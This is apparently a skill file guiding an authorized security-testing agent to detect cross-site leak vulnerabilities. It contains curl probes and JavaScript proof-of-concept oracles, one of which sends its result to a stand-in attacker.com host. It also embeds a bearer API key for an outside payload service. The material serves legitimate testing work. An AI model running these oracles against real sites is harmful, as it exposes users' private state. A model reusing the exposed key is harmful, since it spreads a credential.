---
name: xs-leak
description: "Detect cross-site leak vulnerabilities that allow an attacker page to infer private state about a user on another origin via timing, error events, frame counting, and cache probing."
---

## When to use

Use after loading the owning family playbook: [browser-client-security](../../browser-client-security/SKILL.md).
Apply when the target returns different responses based on authentication state or user-specific data.
Use when CORP, COEP, or SameSite cookie policies may be misconfigured.
Target search endpoints, profile pages, and authenticated resources that vary by user.
Do not use when all responses are identical regardless of authentication state.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Endpoint inventory of user-specific or state-dependent responses.
- Baseline response characteristics (status code, size, timing, frame count) for authenticated vs anonymous.
- Known cookie policies (SameSite, Secure, HttpOnly).
- Known CORP/COEP/COOP headers.
- Two owned accounts for cross-account testing.
- An attacker-controlled origin for hosting probe pages.
- Evidence storage with redaction rules.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world XS-Leak techniques:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"XS-Leak","limit":5}'
```

## Procedure

1. **Identify state-dependent responses.** Find endpoints that return different content for different users or auth states.
2. **Check CORP headers.** Verify if `Cross-Origin-Resource-Policy` is set; missing CORP enables many leak vectors.
3. **Check SameSite cookies.** Verify if cookies use `SameSite=Lax` or `None`; `None` enables cross-site inclusion.
4. **Check COOP/COEP.** Verify `Cross-Origin-Opener-Policy` and `Cross-Origin-Embedder-Policy` headers.
5. **Test frame counting.** Embed target in iframe and count `window.frames.length` — different values reveal user state.
6. **Test timing sidechannel.** Measure fetch timing for authenticated vs anonymous requests from attacker origin.
7. **Test error events.** Embed target as `<img>`, `<script>`, `<link>` and observe onload vs onerror events.
8. **Test cache probing.** Check if a resource was cached (fast load = previously visited) using timing.
9. **Test postMessage leaks.** Check if the target sends sensitive data via postMessage to any origin.
10. **Test redirect detection.** Observe if a login-gated page redirects (detectable via onload timing or frame URL).
11. **Test response size leak.** Use `performance.getEntriesByName()` to detect transferSize differences.
12. **Test content-type sniffing.** Embed target as script/image and detect type-based error differences.
13. **Run negative control.** Confirm that identical requests from same-origin do not leak.
14. **Assess inferred information.** Document exactly what private state is detectable cross-origin.
15. **Stop at proof.** Demonstrate one leaked bit of state; do not build a full extraction.
16. **Hand off.** Return to parent family, then to triage-validation.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Check CORP header on user-specific endpoint

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" -D- \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/profile" 2>&1 | grep -i "cross-origin-resource-policy\|cross-origin-opener\|cross-origin-embedder"
```

### Check SameSite cookie attribute

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" -D- \
  "https://TARGET/api/login" 2>&1 | grep -i "set-cookie\|samesite"
```

### Timing probe — authenticated endpoint

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer VALID_TOKEN" \
  "https://TARGET/api/search?q=testuser"
```

### Timing probe — unauthenticated (compare timing)

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} TIME:%{time_total} SIZE:%{size_download}\n" \
  "https://TARGET/api/search?q=testuser"
```

### PostMessage leak check — Origin header probe

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Origin: https://evil.com" \
  "https://TARGET/api/profile"
```

## Evidence requirements

- CORP/COEP/COOP header audit results (present or missing).
- SameSite cookie attribute values.
- Demonstrated state-dependent response differential (timing, size, status, error).
- Negative control from same-origin showing no leak.
- Identified leak vector (frame count, timing, error event, cache, etc.).

## Outputs and hand-off

Produce a finding note with:
- The missing or weak cross-origin isolation header.
- The leak vector and what state can be inferred.
- Timing or differential evidence.
- Impact assessment (what an attacker page could learn about a victim).

Return to the owning [browser-client-security](../../browser-client-security/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into full exploitation or user targeting.

## Advanced Techniques (PortSwigger Top 10 2025)

### Cross-Site ETag Length Leak (#6, 2025)

Chains ETag length variation with HTTP 431 navigation failure to build a binary XS-Leak oracle.

**Mechanism:**
1. Attacker uses CSRF to control part of a response (e.g., reflected parameter that changes body size)
2. Response size crossing a hex boundary (e.g., 0xFFF → 0x1000) adds one character to the ETag
3. Longer ETag → larger response headers → triggers HTTP 431 (Request Header Fields Too Large)
4. Chromium replaces the current `history` entry on 431 instead of adding a new one
5. `history.length` becomes the binary oracle: unchanged = no size change, changed = size crossed boundary

```javascript
// PoC concept: ETag length oracle
const baseline = history.length;

// Frame the target with CSRF payload that changes response size
const iframe = document.createElement('iframe');
iframe.src = `https://target.com/page?param=${'A'.repeat(padding)}`;
document.body.appendChild(iframe);

// After load, check if history.length changed
setTimeout(() => {
  if (history.length === baseline) {
    // 431 triggered → ETag length changed → target condition TRUE
    fetch('https://attacker.com/leak?result=true');
  } else {
    fetch('https://attacker.com/leak?result=false');
  }
}, 2000);
```

**Constraints:**
- Requires ability to control response size (CSRF to change reflected content)
- Size must cross a hex boundary to change ETag length by 1 character
- Chromium-specific (431 history replacement behavior)
- Requires cross-origin cookies to be sent (SameSite=None or Lax with top-level nav)

### XSS-Leak: Cross-Origin Redirect Oracle (#8, 2025 — Salvatore Abello)

Despite the name, this has nothing to do with XSS. Uses Chromium's connection-pool
exhaustion plus deterministic host-sorting as a timing oracle to infer cross-origin
redirect destinations.

**Mechanism:**
1. Exhaust Chromium's connection pool to target origin (6 connections per host)
2. Send a request to the target that may redirect to an unknown destination
3. Chromium's connection-pool prioritization reveals which host the redirect went to
4. Deterministic host-sorting within the pool creates measurable timing differences
5. By measuring which connections are released/acquired, infer the redirect destination

```javascript
// Concept: exhaust connections to target, then detect redirect destination
const connections = [];
for (let i = 0; i < 6; i++) {
  connections.push(fetch(`https://target.com/slow-endpoint?${i}`, {
    mode: 'no-cors',
    credentials: 'include'
  }));
}

// Now send the request that might redirect
const start = performance.now();
fetch('https://target.com/redirect-endpoint', {
  mode: 'no-cors',
  credentials: 'include'
}).then(() => {
  const elapsed = performance.now() - start;
  // Timing reveals whether redirect went to subdomain A vs B
  // because connection pool behavior differs by destination host
});
```

**What it leaks:**
- Redirect destinations (including subdomain) for authenticated users
- Login status (redirect to login vs dashboard)
- Authorization level (redirect to /admin vs /user)
- A/B test group membership
- Geographic or locale-based routing

### Frame Counting Oracle

```javascript
// Different page states render different numbers of iframes
const w = window.open('https://target.com/search?q=known_term');
setTimeout(() => {
  const frameCount = w.frames.length;
  // 0 frames = no results, 1+ frames = results found
  // Leaks whether a search term matches private data
}, 1000);
```

### Performance API Timing Oracle

```javascript
// Use PerformanceObserver to detect cross-origin resource sizes
const observer = new PerformanceObserver((list) => {
  for (const entry of list.getEntries()) {
    // transferSize is 0 for cross-origin, but duration differs
    if (entry.duration > threshold) {
      // Large response = authenticated (more data)
    } else {
      // Small response = not authenticated (error/redirect)
    }
  }
});
observer.observe({ type: 'resource', buffered: true });

// Trigger the cross-origin request
const img = new Image();
img.src = 'https://target.com/api/private-data';
```

### Error-Based Type Oracles

```javascript
// Script tag: onerror if response is not valid JS
const s = document.createElement('script');
s.src = 'https://target.com/api/users/me';
s.onload = () => { /* 200 JSON response (not valid JS) but loaded */ };
s.onerror = () => { /* 403/401 or CORS blocked */ };
document.body.appendChild(s);

// Image tag: onerror if response is not valid image
const img = new Image();
img.src = 'https://target.com/admin/dashboard';
img.onload = () => { /* Target returned image content */ };
img.onerror = () => { /* Target returned non-image (HTML) = user IS admin */ };
```

### Severity Assessment

| Finding | Severity |
|---|---|
| XS-Leak → login status detection | Low-Medium |
| XS-Leak → search result inference (private data) | Medium |
| XS-Leak → email/username enumeration | Medium |
| XS-Leak → redirect destination leak (auth level) | Medium-High |
| XS-Leak → cross-origin data extraction (bit-by-bit) | High |
| XS-Leak → combined with CSRF for state manipulation | High |

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- XS-Leaks Wiki: https://xsleaks.dev/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- PortSwigger Top 10 2025 #6: Cross-Site ETag Length Leak (arkark_)
- PortSwigger Top 10 2025 #8: XSS-Leak Cross-Origin Redirect Oracle (Salvatore Abello)
- MDN Web Docs: Cross-site leaks (XS-Leaks)
